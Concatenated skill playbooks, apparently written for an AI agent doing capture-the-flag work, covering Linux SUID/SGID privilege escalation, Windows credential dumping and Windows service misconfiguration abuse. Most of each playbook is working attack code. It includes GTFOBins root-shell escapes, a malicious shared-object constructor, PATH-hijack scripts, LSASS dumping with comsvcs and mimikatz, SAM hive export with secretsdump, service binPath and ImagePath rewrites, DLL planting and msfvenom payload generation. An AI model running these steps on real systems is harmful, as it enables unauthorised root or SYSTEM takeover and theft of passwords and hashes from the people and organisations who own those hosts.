- CVE-2023-22809 sudoedit: https://nvd.nist.gov/vuln/detail/CVE-2023-22809
- CVE-2019-14287 runas -1: https://nvd.nist.gov/vuln/detail/CVE-2019-14287

## Source: Salman0x01-ctf-ai-agent-skills/instructions/host-linux/suid-sgid.md

---
name: suid-sgid
category: host-linux
triggers: ["SUID binary", "SGID binary", "perm -4000", "find suid", "GTFOBins SUID", "shared object injection", "PATH abuse suid"]
tools: ["find", "GTFOBins", "gcc", "strings", "ltrace", "strace"]
priority: high
description: Enumerate and exploit set-uid/set-gid binaries via GTFOBins escapes, shared-object injection, or PATH abuse.
---
# SUID / SGID Privilege Escalation

## Trigger context
Enumeration found one or more files with the SUID bit (`-rwsr-xr-x`, perm `4000`) or SGID bit (`-rwxr-sr-x`, perm `2000`). A SUID-root binary runs with root's euid regardless of who launches it, so abusing one yields root.

## Objective
Turn a SUID-root (or SGID) binary into arbitrary code execution as root (or the file's group), producing a privileged shell or a write to a root-only resource.

## Methodology (decision tree)
1. Enumerate SUID and SGID files across the whole filesystem.
2. Subtract the defaults (passwd, sudo, mount, ping, su, umount, pkexec, etc. are normal) and focus on anything unusual: custom binaries, scripting interpreters, archivers, editors, non-standard paths.
3. For each candidate:
   - GTFOBins has a **SUID** entry -> use its `-p` escape.
   - Custom binary -> `strings`/`ltrace`/`strace` it. Does it call another program by relative name (PATH abuse), run `system()`/`popen()`, or `dlopen()` a writable library (SO injection)?
   - Known package with a CVE (e.g. old `pkexec`, `screen`, `exim`) -> match version.
4. Remember `-p` on the spawned shell — without it bash/dash drop the elevated euid.

## Commands & payloads
```bash
# --- Enumerate ---
find / -perm -4000 -type f 2>/dev/null            # SUID
find / -perm -2000 -type f 2>/dev/null            # SGID
find / -perm -u=s -type f 2>/dev/null -exec ls -la {} \;   # with details
# Compare against a known-good list to spot the odd one out.

# --- Direct GTFOBins SUID escapes (note the -p everywhere) ---
./find . -exec /bin/sh -p \; -quit                # find
./bash -p                                         # if bash itself is SUID
cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash 2>/dev/null   # (if you can set the bit)
./vim -c ':py3 import os; os.execl("/bin/sh","sh","-pc","reset; exec sh -p")'   # vim
./less /etc/profile      # then !/bin/sh -p    (less inherits euid)
./nmap --interactive     # old nmap: !sh
./python -c 'import os; os.setuid(0); os.system("/bin/sh")'   # python SUID
./env /bin/sh -p                                  # env
./cp --preserve=mode ...  # cp SUID -> overwrite /etc/passwd or a root cron
./systemctl / ./start-stop-daemon / ./tar / ./nano / ./awk  # all have GTFOBins SUID entries

# --- Shared-object (.so) injection ---
strace -v -f -e trace=open,openat,stat ./vuln_suid 2>&1 | grep -iE 'so$|ENOENT'  # find a missing/writable lib
ltrace ./vuln_suid                                 # spot dlopen / library calls
cat > /tmp/lib.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
static void inj() __attribute__((constructor));
void inj(){ setuid(0); setgid(0); system("/bin/bash -p"); }
EOF
gcc -shared -fPIC -o /path/to/missing_or_writable.so /tmp/lib.c
./vuln_suid                                        # loads our .so as root

# --- PATH abuse: SUID binary calls e.g. `service`/`ps`/`id` by relative name ---
strings ./vuln_suid | grep -iE 'system|popen|exec|/bin/|service|ps|cat'  # spot the call
cd /tmp
printf '#!/bin/bash\ncp /bin/bash /tmp/rb; chmod +s /tmp/rb\n' > service   # fake the called cmd
chmod +x service
export PATH=/tmp:$PATH
./vuln_suid                                         # runs our fake `service` as root
/tmp/rb -p                                          # rootbash
```

## Branching logic
- Binary is a standard interpreter/tool with a GTFOBins SUID entry -> use it directly with `-p`.
- Custom binary calling `system("cmd")`/`popen` with a **relative** command name -> PATH hijack (fastest win).
- Custom binary calling `system("/bin/sh -c 'ID'")` where ID is not absolute, or `execlp` -> also PATH.
- `dlopen()` of a relative/writable `.so`, or an ENOENT on a lib in a writable dir -> SO injection.
- Full absolute paths everywhere and no shell-out -> look for a buffer overflow / format string, or move on to another vector.
- SGID (not SUID) binary -> you gain the file's GROUP, not uid 0. Useful if that group can read `/etc/shadow`, write cron, or access sockets — chain it.
- `cp`/`tar`/`dd` SUID -> don't spawn a shell; instead overwrite `/etc/passwd` (add a root user) or drop a root cron.

## Common pitfalls
- Omitting `-p`: modern bash/dash reset euid->ruid on startup, silently dropping you back to your own user. Always `-p`, and verify with `id`.
- Assuming every SUID binary is exploitable — most defaults are hardened. Focus effort on the anomalies.
- `noexec` on the mount where you compiled the `.so` won't matter (the SUID binary loads it), but a `.so` with wrong arch/permissions fails silently — match arch (`file ./vuln_suid`) and make it world-readable.
- PATH hijack fails if the SUID program hard-codes absolute paths or drops the environment — check with `strings`/`ltrace` first.
- Bash refuses to honour SUID on its own script wrappers; the SUID bit only matters on the ELF/interpreter actually exec'd.

## Proof / verification
- `id` inside the spawned shell shows `euid=0(root)` (or `uid=0` after setuid).
- Independent proof: read `/etc/shadow`, or `cat /root/root.txt`.
- For SO injection, confirm your constructor ran (a marker file or the shell prompt) rather than assuming.

## Cross-references
- `sudo-gtfobins.md` — same GTFOBins tools, sudo context (no `-p`).
- `cron-path-hijack.md` — deeper PATH-hijack and writable-dir mechanics.
- `capabilities.md` — `cap_setuid` binaries behave like SUID without the bit.
- `kernel-and-misc-privesc.md` — pkexec/other setuid-helper CVEs.

## Credible sources
- GTFOBins (SUID function): https://gtfobins.github.io/
- HackTricks SUID/SGID abuse: https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html
- GTFOBins find (SUID example): https://gtfobins.github.io/gtfobins/find/
- PayloadsAllTheThings Linux privesc: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Linux%20-%20Privilege%20Escalation.md

## Source: Salman0x01-ctf-ai-agent-skills/instructions/host-windows/credential-hunting.md

---
name: credential-hunting
category: host-windows
triggers: ["SAM", "SYSTEM hive", "LSASS", "mimikatz", "autologon", "unattend.xml", "cmdkey", "DPAPI", "wifi password", "saved credentials", "findstr password", "secretsdump"]
tools: ["reg", "mimikatz", "secretsdump.py", "cmdkey", "runas", "netsh", "findstr", "powershell", "comsvcs.dll", "LaZagne.exe"]
priority: high
description: Hunt stored Windows credentials - SAM/SYSTEM hives, LSASS, autologon and unattend files, saved creds, DPAPI, and Wi-Fi keys - to escalate or move laterally.
---
# Windows Credential Hunting

## Trigger context
You have a shell (any privilege) and want passwords/hashes for lateral movement or escalation - either directly, or after gaining SYSTEM/SeBackup to unlock protected stores. Many boxes store admin creds in cleartext config, registry, or credential vaults.

## Objective
Recover reusable secrets: local hashes (SAM), domain/cached creds (LSASS), plaintext passwords (autologon, unattend, config files), stored vault creds (cmdkey/DPAPI), and Wi-Fi keys.

## Methodology (decision tree)
1. Quick wins first - cheap, no privilege needed:
   - `cmdkey /list` (saved creds you may `runas`), autologon registry, Wi-Fi keys, history files, config/xml grep.
2. If SYSTEM or SeBackup: dump SAM+SYSTEM (local hashes) and LSASS (logon sessions, cached domain creds).
3. Harvest credential managers and DPAPI blobs; run LaZagne to sweep browsers/apps.
4. Take everything offline: crack SAM/NTLM (hashcat), or pass-the-hash.
5. Feed results to lateral movement / re-auth as a higher-priv user.

## Commands & payloads
Fast, low-priv sweeps:
```cmd
cmdkey /list
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AutoAdminLogon
netsh wlan show profiles
netsh wlan show profile name="SSID" key=clear
```
Grep filesystem/registry for passwords:
```cmd
findstr /si password *.txt *.ini *.config *.xml *.ps1 *.bat 2>nul
reg query HKLM /f password /t REG_SZ /s
reg query HKCU /f password /t REG_SZ /s
```
Common credential file locations:
```cmd
type C:\Windows\Panther\Unattend.xml
type C:\Windows\Panther\Unattended.xml
type C:\Windows\System32\Sysprep\sysprep.xml
type C:\unattend.xml
dir /s /b C:\*sysprep* C:\*unattend*
type %USERPROFILE%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type C:\ProgramData\...\web.config
```
Use saved creds without knowing the password:
```cmd
runas /savecred /user:DOMAIN\admin "C:\Windows\Temp\rev.exe"
```
Dump SAM + SYSTEM (needs SYSTEM or SeBackupPrivilege):
```cmd
reg save HKLM\SAM  C:\Temp\SAM
reg save HKLM\SYSTEM C:\Temp\SYSTEM
reg save HKLM\SECURITY C:\Temp\SECURITY
```
```bash
# offline on attacker
secretsdump.py -sam SAM -system SYSTEM -security SECURITY LOCAL
```
Dump LSASS (choose one):
```cmd
rundll32.exe C:\windows\system32\comsvcs.dll, MiniDump <lsass_pid> C:\Temp\lsass.dmp full
```
```text
mimikatz # privilege::debug
mimikatz # sekurlsa::logonpasswords
mimikatz # lsadump::sam
mimikatz # sekurlsa::tickets
```
DPAPI + Credential Manager:
```text
mimikatz # dpapi::cred /in:"%APPDATA%\Microsoft\Credentials\<blob>"
mimikatz # vault::cred /patch
mimikatz # dpapi::masterkey /in:"...\Protect\<SID>\<GUID>" /rpc
```
Broad sweep tool:
```cmd
LaZagne.exe all
```
Get LSASS pid:
```cmd
tasklist /fi "imagename eq lsass.exe"
```

## Branching logic
- Have `cmdkey` entry -> try `runas /savecred` before anything heavier.
- Got autologon `DefaultPassword` cleartext -> reuse directly (often local admin).
- Only low-priv, no SYSTEM -> exhaust config/registry/Wi-Fi/history; if you need hives, first escalate via `token-impersonation-potato` (SeBackup) then return here.
- Dumped NTLM hashes -> pass-the-hash (`psexec.py -hashes`, `evil-winrm -H`) or crack with hashcat mode 1000.
- LSASS blocked by Credential Guard/PPL -> pivot to DPAPI, files, or LaZagne.

## Common pitfalls
- LSASS is protected on modern hosts (RunAsPPL / Credential Guard) - a raw dump fails; comsvcs MiniDump still needs SeDebug/SYSTEM.
- `reg save HKLM\SAM` requires SYSTEM or SeBackup - as a normal user it is Access Denied.
- EDR flags mimikatz and comsvcs MiniDump heavily; prefer offline parsing of a quietly copied hive.
- DPAPI blobs need the user's masterkey (their password or the domain backup key) to decrypt.
- Wi-Fi `key=clear` only reveals keys for profiles this machine stored.
- Unattend passwords are often base64 in the `<Password>` element - decode before use.

## Proof / verification
- secretsdump prints `user:rid:lmhash:nthash:::` - validate by authenticating (`crackmapexec smb HOST -u user -H nthash`).
- `runas /savecred` spawns a process as the saved user - confirm with `whoami`.
- Cleartext password validated by a successful logon (WinRM/SMB/RDP).

## Cross-references
- `token-impersonation-potato.md` (SeBackup/SeDebug unlock hive/LSASS dumps)
- `windows-enum-winpeas.md`
- `uac-and-registry.md`

## Credible sources
- HackTricks - Windows Local Privilege Escalation (Credentials): https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/index.html
- HackTricks - Mimikatz: https://book.hacktricks.wiki/en/windows-hardening/stealing-credentials/credentials-mimikatz.html
- PayloadsAllTheThings - Windows Privilege Escalation (credential sections): https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md
- Impacket secretsdump: https://github.com/fortra/impacket/blob/master/examples/secretsdump.py
- LaZagne: https://github.com/AlessandroZ/LaZagne
- LOLBAS - comsvcs.dll MiniDump: https://lolbas-project.github.io/lolbas/Libraries/comsvcs/

## Source: Salman0x01-ctf-ai-agent-skills/instructions/host-windows/service-misconfigurations.md

---
name: service-misconfigurations
category: host-windows
triggers: ["unquoted service path", "insecure service permissions", "weak binary permissions", "DLL hijacking", "writable service registry", "sc config", "binPath", "accesschk", "SERVICE_CHANGE_CONFIG"]
tools: ["sc", "accesschk.exe", "wmic", "powershell", "icacls", "PowerUp.ps1", "cmd"]
priority: high
description: Enumerate and exploit misconfigured Windows services - insecure permissions, unquoted paths, weak binary/registry ACLs, and DLL hijacking - to run code as SYSTEM.
---
# Windows Service Misconfigurations

## Trigger context
Enumeration (winPEAS/PowerUp) flagged a service you can influence, or you want to hunt manually. Services usually run as `LocalSystem`; changing what they execute, or where they execute from, yields SYSTEM. Assumes a low-priv shell.

## Objective
Cause a SYSTEM-context service to execute an attacker-controlled binary/DLL by abusing one of: (1) modifiable service config, (2) unquoted service path, (3) writable service binary, (4) writable service registry key, or (5) a hijackable DLL search path. Then restart the service.

## Methodology (decision tree)
1. Enumerate services and their run-as accounts and start type.
2. For each candidate check, in order of reliability:
   - Can I reconfigure the service? (`SERVICE_CHANGE_CONFIG` / `SERVICE_ALL_ACCESS`) -> rewrite `binPath`. Most reliable.
   - Is the `ImagePath` unquoted AND contains spaces AND has a writable intermediate directory? -> plant `C:\Program.exe` style binary.
   - Can I overwrite the service binary itself? (writable file, weak ACL) -> replace it.
   - Can I write the service's registry key under HKLM\SYSTEM\CurrentControlSet\Services? -> change ImagePath.
   - Does the service load a DLL from a writable/missing path? -> DLL hijack.
3. Confirm you can (re)start the service - `net stop`/`net start`, `sc stop`/`sc start`, or wait for reboot/`AUTO_START`. No restart path = no win (note it and move on).
4. Verify SYSTEM code execution.

## Commands & payloads
Enumerate services:
```cmd
sc query state= all
wmic service get Name,DisplayName,PathName,StartMode,StartName
sc qc <ServiceName>
```
PowerUp does all service checks at once:
```powershell
. .\PowerUp.ps1
Get-ModifiableServiceFile   # writable service binaries
Get-UnquotedService         # unquoted paths
Get-ModifiableService       # reconfigurable services
Invoke-AllChecks
```
(1) Modifiable service config - rewrite binPath (note the required space after `=`):
```cmd
accesschk.exe /accepteula -uwcqv "Users" <ServiceName>
sc config <ServiceName> binPath= "C:\Windows\Temp\rev.exe" obj= LocalSystem
sc config <ServiceName> binPath= "cmd /c net localgroup administrators <user> /add"
sc stop <ServiceName> & sc start <ServiceName>
```
Or via PowerUp helpers:
```powershell
Invoke-ServiceAbuse -Name '<ServiceName>' -Command "net localgroup administrators <user> /add"
```
(2) Unquoted service path - find and exploit:
```cmd
wmic service get name,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\" | findstr /i /v """
REM e.g. ImagePath = C:\Program Files\Vuln App\service.exe  -> plant these, first writable wins:
REM   C:\Program.exe   |   C:\Program Files\Vuln.exe
accesschk.exe /accepteula -uwdq "C:\Program Files\Vuln App\"
copy rev.exe "C:\Program Files\Vuln App\service.exe"   REM only if that dir is writable
```
(3) Writable service binary - overwrite in place:
```cmd
accesschk.exe /accepteula -quv "C:\Path\service.exe"
icacls "C:\Path\service.exe"
copy /y rev.exe "C:\Path\service.exe"
```
(4) Writable service registry key - change ImagePath:
```cmd
accesschk.exe /accepteula -kvuqsw "HKLM\SYSTEM\CurrentControlSet\Services\<ServiceName>"
reg add "HKLM\SYSTEM\CurrentControlSet\Services\<ServiceName>" /v ImagePath /t REG_EXPAND_SZ /d "C:\Windows\Temp\rev.exe" /f
```
(5) DLL hijacking - find a missing/writable DLL in the service's search path (use Procmon offline, or check known-vuln DLLs), then drop a malicious DLL exporting the needed function:
```cmd
REM place evil DLL earlier in search order (app dir first, then System32, then PATH dirs)
copy evil.dll "C:\Path\In\SearchOrder\needed.dll"
```
Generate a simple SYSTEM-adder service binary (msfvenom):
```bash
msfvenom -p windows/x64/exec CMD='net localgroup administrators <user> /add' -f exe -o rev.exe
```

## Branching logic
- Cannot restart the service and it is not AUTO_START at boot -> record for a post-reboot opportunity; pivot to `token-impersonation-potato` or `credential-hunting`.
- accesschk shows only `SERVICE_QUERY_*` (no CHANGE_CONFIG) -> config rewrite is out; fall back to unquoted-path / binary / registry / DLL vectors.
- Writable directory but not the binary -> unquoted-path plant or DLL hijack.
- Nothing service-related is exploitable -> back to `windows-enum-winpeas` and try another category.

## Common pitfalls
- Forgetting the space after `=` in `sc config binPath= "..."` (syntax fails silently otherwise).
- Service binary must be a real Windows service that reports to the SCM; a plain payload may cause `1053` timeout - the command still often runs before the SCM kills it, but use a service-aware wrapper for reliability.
- Unquoted path only exploitable if an intermediate directory is writable AND the path has a space; a quoted path is not vulnerable.
- Overwriting a running binary fails while the file is locked - stop the service first.
- Restart requires `SERVICE_START`/`SERVICE_STOP`; you may have CHANGE_CONFIG but not restart rights.
- DLL hijack needs the correct exported function or the host process crashes.

## Proof / verification
- Re-run `sc qc <ServiceName>` to confirm the new `BINARY_PATH_NAME`.
- After restart, confirm the payload ran: check `net localgroup administrators`, a dropped file with SYSTEM owner (`icacls`), or your SYSTEM shell's `whoami`.

## Cross-references
- `windows-enum-winpeas.md`
- `token-impersonation-potato.md`
- `uac-and-registry.md` (scheduled tasks / autoruns are a related "run as X" vector)

## Credible sources
- HackTricks - Windows Local Privilege Escalation (Services): https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/index.html
- PayloadsAllTheThings - Windows Privilege Escalation: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md
- PowerSploit PowerUp: https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1
- Microsoft sc.exe reference: https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/sc-config
- HackTricks - DLL Hijacking: https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/dll-hijacking/index.html

... [additional sources omitted from this playbook; see skills/PROVENANCE.md]
